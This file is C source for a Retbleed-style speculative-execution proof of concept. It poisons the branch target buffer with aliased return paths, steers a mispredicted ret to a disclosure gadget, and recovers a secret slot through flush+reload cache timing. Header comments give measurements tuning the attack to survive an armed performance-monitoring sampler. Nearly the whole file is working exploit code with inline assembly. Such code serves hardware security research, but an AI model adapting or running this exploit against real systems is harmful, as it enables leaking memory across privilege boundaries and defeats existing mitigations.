// SPDX-License-Identifier: GPL-3.0-only
//
// PMI-armed-core hardening (pmu_sync_sampler, period 50,000), measured with
// diag_ret.c in this directory; everything else is upstream ret_bti.c:
//  1. The training loop runs after reload_range instead of before the
//     attack setup, so the aliased BTB slot is poisoned right before the
//     next round's attack, inside the same inter-PMI window. On the armed
//     core the sampler's NMI erodes the poison between rounds: ~21-50
//     hits/999 rounds in the upstream order, ~350/999 with training at
//     the end of the round.
//  2. reload_range (common.h) uses lfence+rdtsc pairs instead of the
//     CPUID-serialized ones: the upstream scan cost ~3k cycles/line, so
//     slot SECRET was read ~25-30k cycles after the attack - inside the
//     window where the next PMI removes the transiently loaded line
//     (encode survival on the armed core: ~75% at +10k, 42% at +20k, 3%
//     at +45k; read within ~2k of the attack it survives like on a clean
//     core). The fast scan reads all 16 slots within ~2k of the attack.
//  3. judge THRESHOLD 400 -> 50: noise slots measure 0-2 hits per 999
//     rounds in every measurement, on both armed and clean cores; the
//     criterion is separation from noise, not signal strength.
// The fast scan shortens a round from ~110k to ~8.4k cycles; ROUNDS is
// sized so a 4-attempt run captures ~2000 PMI samples at period 50,000
// (see the ROUNDS comment).
//
// Build at -O0 (never -O1 for these PoCs; the Makefile rule enforces it).
#include "common.h"
#include <err.h>
#include <string.h>
#include <stdlib.h>
#include <sched.h>
#include "poc.h"

// reload buffer entry that will turn hot as a reslut of mispeculation
#define SECRET 10

#define ROUNDS 3150
// ROUNDS is sized so a 4-attempt run is ~2000 trimmed PMI samples at period
// 50,000 (~41 ms at the pinned 2.4 GHz, ~8.4k cycles per -O0 round).
// Measured ~0.157 trimmed samples/round on this host: 2900 rounds landed
// 1823, 3150 lands ~1980. 999 rounds gave only ~700 samples.

// separation-from-noise criterion; noise slots measure 0-2 hits/999.
#define THRESHOLD 50

// poisoning iterations after each attack round; 3 upstream.
#define TRAIN_ROUNDS 3

// RB, reload buffer
#define RB_PTR 0x13000000
#define RB_STRIDE_BITS 12
#define RB_SLOTS 0x10

// COFFEE LAKEs, these addresses should collide if the lower 13 bits are
// matching.
#define BR_SRC1 0x120000000
#define BR_SRC2 0x100200000

typedef unsigned long u64;
typedef unsigned char u8;
__attribute__((aligned(4096))) static u64 results[RB_SLOTS] = {0};

// discloure gadget. leak content of "rdi", which is number 0 -- RB_SLOTS
void train_dst();
asm(
    ".align 0x1000\n\t"
    "train_dst:\n\t"
    "shl $" xstr(RB_STRIDE_BITS) ", %rdi\n\t"
                                 "mov " xstr(RB_PTR) "(%rdi), %rax\n\t"
                                                     "lfence\n\t" // stop here when speculating ;)
                                                     "jmp flush\n\t");

// the spec_dst is the real path. we want to land at train_dst instead of here
// to have a successful misprediction.
void spec_dst();
asm(
    "spec_dst:\n\t"
    "lfence\n\t" // stop here when speculating ;)
    "jmp reload\n\t");

__attribute__((aligned(1024))) static void print_results(u64 *results, int n)
{
    for (int i = 0; i < n; ++i)
    {
        printf("%lu ", results[i]);
    }
    puts("");
}

__attribute__((aligned(1024))) static int judge(u64 *results, int n)
{
    for (int i = 0; i < n; ++i)
    {
        if (i != SECRET && results[i] > results[SECRET])
            return 0;
    }
    if (results[SECRET] < THRESHOLD)
        return 0;
    return 1;
}


// use return instruction to mispredict
#define USE_RET
// use return instruction for training
// #define USE_RET_TRAINING

/**
 * Calling this template, because this code is never directly executed. It is
 * copied to BR_SRC1 and executed there. We have two macros that changes the
 * behavior.
 * - USE_RET: the interesting one, using ret instruction when returning from the
 *   mispredicting function, otherwise it uses jmp *
 * - USE_TRAINING_RET: use a ret for training. use a jmp* otherwise.
 *
 * The table below displays what we've observed with the combination of the two:
 *
 *  Tr \ Sp | ret | jmp*
 *  --------+-----+------
 *  ret     |  Y  |  N (training with ret does not seem to affect jmp*)
 *  jmp*    |  Y  |  Y
 *
 */
void br_src_training_tmpl_end();
void br_src_training_tmpl();
asm(
    ".align 0x80000\n\t"
    "br_src_training_tmpl:\n\t"
    "mfence\n\t"
#ifdef USE_RET_TRAINING
    "push (%r8)\n\t"
    "ret\n\t"
#else
    "nop\n\t"
    "jmp *(%r8)\n\t"
#endif
    "br_src_training_tmpl_end:\n\t");

void br_src_mispredict_tmpl_end();
void br_src_mispredict_tmpl();
asm(
    ".align 0x80000\n\t"
    "br_src_mispredict_tmpl:\n\t"
    "mfence\n\t"
#ifdef USE_RET
    "nop\n\t" // magic ;)
    "push (%r8)\n\t"
    "ret\n\t"
#else // USE_RET
    "nop\n\t"
    "jmp *(%r8)\n\t"
#endif
    "br_src_mispredict_tmpl_end:\n\t");

// somehow adding more does not improve results. 29 works well on Coffee Lake
// but 29 does not work at all on Coffee Lake Refresh. To make Coffee Lake
// Refresh mispredict on returns, set it to 28
#define RET_PATH_LENGTH 29
#define TRAIN_PATH 0x280000

int main(int argc, char *argv[])
{
    struct poc_options options = poc_parse(argc, argv, 4);
    struct poc_result result = poc_results(options.attempts, options.attempts);
    for (unsigned attempt = 0; attempt < options.attempts; attempt++)
    {
        memset(results, 0, sizeof(results[0]) * RB_SLOTS);
        // somehow we're not always getting THP, so we map with HUGETLB here instead
        MAP_OR_DIE((u8 *)RB_PTR, 1 << 21, PROT_RW, MMAP_FLAGS | MAP_HUGETLB, -1, 0);

        u64 dst_ptr = 0;
        u64 ret_path[RET_PATH_LENGTH] = {0};
        u64 br_src_training_sz = br_src_training_tmpl_end - br_src_training_tmpl;
        u64 br_src_mispredict_sz = br_src_mispredict_tmpl_end - br_src_mispredict_tmpl;

        MAP_OR_DIE((u8 *)(TRAIN_PATH & ~0xfff), 0x1000, PROT_RWX, MMAP_FLAGS, -1, 0);
        memcpy((u8 *)TRAIN_PATH, "\xc3", 1); // ret;
        MAP_OR_DIE((u8 *)(BR_SRC1 & ~0xfff), PG_ROUND(br_src_training_sz), PROT_RWX, MMAP_FLAGS, -1, 0);
        MAP_OR_DIE((u8 *)(BR_SRC2 & ~0xfff), PG_ROUND(br_src_mispredict_sz), PROT_RWX, MMAP_FLAGS, -1, 0);
        memcpy((u8 *)BR_SRC1, br_src_training_tmpl, br_src_training_sz);
        memcpy((u8 *)BR_SRC2, br_src_mispredict_tmpl, br_src_mispredict_tmpl_end - br_src_mispredict_tmpl);

        for (int i = 0; i < ROUNDS; ++i)
        {
            for (int j = 0; j < RET_PATH_LENGTH; ++j)
            {
                ret_path[j] = TRAIN_PATH;
            }
            // now we change it so that we jump to spec_dst instead of train_dst,
            // spec_dst does nothing. But we will still observe train_dst being
            // executed
            dst_ptr = (u64)spec_dst;
            flush_range(RB_PTR, 1 << RB_STRIDE_BITS, RB_SLOTS);
            asm(
                "mov %0, %%r8\n\t"
                "mov $" xstr(SECRET) ", %%rdi\n\t"
                                     "pushq %[br_src]\n\t"
                                     "mov %[retp], %%r10 \n\t"
                                     ".rept " xstr(RET_PATH_LENGTH) "\n\t"
                                                                    "pushq (%%r10)\n\t"
                                                                    "add $8, %%r10\n\t"
                                                                    ".endr\n\t"
                                                                    "ret\n\t" ::"r"(&dst_ptr),
                [retp] "r"(ret_path), [br_src] "r"(BR_SRC2) : "rax", "rdi", "r8", "r10");
            // come back  from spec_dst here.
            asm("reload:");
            reload_range(RB_PTR, 1 << RB_STRIDE_BITS, RB_SLOTS, results);
            // Train at the end of the round so the aliased BTB slot is
            // poisoned right before the next round's attack, inside the
            // same inter-PMI window (see header comment for measurements).
            dst_ptr = (u64)train_dst; // activate CL
            for (int j = 0; j < TRAIN_ROUNDS; ++j)
            {
                asm(
                    "mov %0, %%r8\n\t"
                    "mov $0x2, %%rdi\n\t" // can be anything in bounds of RB
                    "pushq %[br_src]\n\t"
                    "mov %[retp], %%r10 \n\t"
                    ".rept " xstr(RET_PATH_LENGTH) "\n\t"
                                                   "pushq (%%r10)\n\t"
                                                   "add $8, %%r10\n\t"
                                                   ".endr\n\t"
                    "ret\n\t" ::"r"(&dst_ptr),
                    [retp] "r"(ret_path), [br_src] "r"(BR_SRC1) : "rax", "rdi", "r8", "r10");
                // come back here from train_dst
                asm("flush:lfence");
            }
        }
        result.values[result.attempted++] = judge(results, RB_SLOTS) ? 1 : 0;
        if (result.values[attempt])
            result.correct++;
        // print_results(results, RB_SLOTS);
        munmap((u8 *)RB_PTR, 1 << 21);
        munmap((u8 *)(TRAIN_PATH & ~0xfff), 0x1000);
        munmap((u8 *)(BR_SRC1 & ~0xfff), PG_ROUND(br_src_training_sz));
        munmap((u8 *)(BR_SRC2 & ~0xfff), PG_ROUND(br_src_mispredict_sz));
    }
    return poc_report("retbleed", "signal", &result);
}
